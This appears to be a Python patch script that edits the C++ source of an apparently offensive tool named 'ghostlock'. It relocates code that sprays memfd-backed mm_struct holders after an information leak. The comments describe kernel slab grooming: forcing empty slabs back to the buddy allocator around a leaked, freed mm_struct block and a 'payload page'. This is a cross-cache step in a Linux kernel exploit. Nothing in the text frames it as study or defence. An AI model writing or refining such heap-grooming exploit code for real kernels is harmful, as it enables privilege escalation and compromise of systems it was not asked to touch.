"""The extra-holder block landed inside the GLK_SEND_EARLY branch, so its vector
is out of scope where the fds are released.  Declare it at function scope and
create the holders right after the payload page is built."""
import io

P = r"ghostlock-app\src\core\support\util.cpp"
s = io.open(P, encoding="utf-8").read()

BLOCK = """        /* Extra mm holders created *after* the leak: they consume fresh slabs, so
         * they cannot shift the block the leak reported, but releasing them
         * together with the rest pushes the cache past min_partial and forces
         * the empty slabs back to the buddy allocator. */
        std::vector<int32_t> extra_memfds;
        if (const char *extra_env = std::getenv("GLK_EXTRA_SLABS");
            extra_env != nullptr && *extra_env != '\\0') {
            const size_t extra_slabs =
                    static_cast<size_t>(std::strtoul(extra_env, nullptr, 10));
            extra_memfds.reserve(extra_slabs * mm_objs_per_slab);
            for (size_t i = 0; i < extra_slabs * mm_objs_per_slab; i++) {
                const int32_t fd = clone_memfd();
                if (fd < 0) break;
                extra_memfds.push_back(fd);
            }
            pr_info("extra slabs: %zu holders created\\n", extra_memfds.size());
        }
"""
assert BLOCK in s, "inserted block not found"
s = s.replace(BLOCK, "", 1)

# function-scope declaration, next to the other page state
DECL_ANCHOR = "        const bool send_early = std::getenv(\"GLK_SEND_EARLY\") != nullptr;"
assert DECL_ANCHOR in s
s = s.replace(DECL_ANCHOR,
              "        std::vector<int32_t> extra_memfds;\n" + DECL_ANCHOR, 1)

# create them right after the payload page exists (i.e. after the leak)
CREATE_ANCHOR = """        /* GLK_SEND_EARLY: the leaked mm_struct block must still be free"""
CREATE = """        /* Extra mm holders created *after* the leak: they consume fresh slabs, so
         * they cannot shift the block the leak reported, but releasing them with
         * the rest pushes the cache past min_partial and forces the empty slabs
         * back to the buddy allocator. */
        if (const char *extra_env = std::getenv("GLK_EXTRA_SLABS");
            extra_env != nullptr && *extra_env != '\\0') {
            const size_t extra_slabs =
                    static_cast<size_t>(std::strtoul(extra_env, nullptr, 10));
            extra_memfds.reserve(extra_slabs * mm_objs_per_slab);
            for (size_t i = 0; i < extra_slabs * mm_objs_per_slab; i++) {
                const int32_t fd = clone_memfd();
                if (fd < 0) break;
                extra_memfds.push_back(fd);
            }
            pr_info("extra slabs: %zu holders created\\n", extra_memfds.size());
        }
""" + CREATE_ANCHOR
assert CREATE_ANCHOR in s
s = s.replace(CREATE_ANCHOR, CREATE, 1)

io.open(P, "w", encoding="utf-8", newline="\n").write(s)
print("patched")
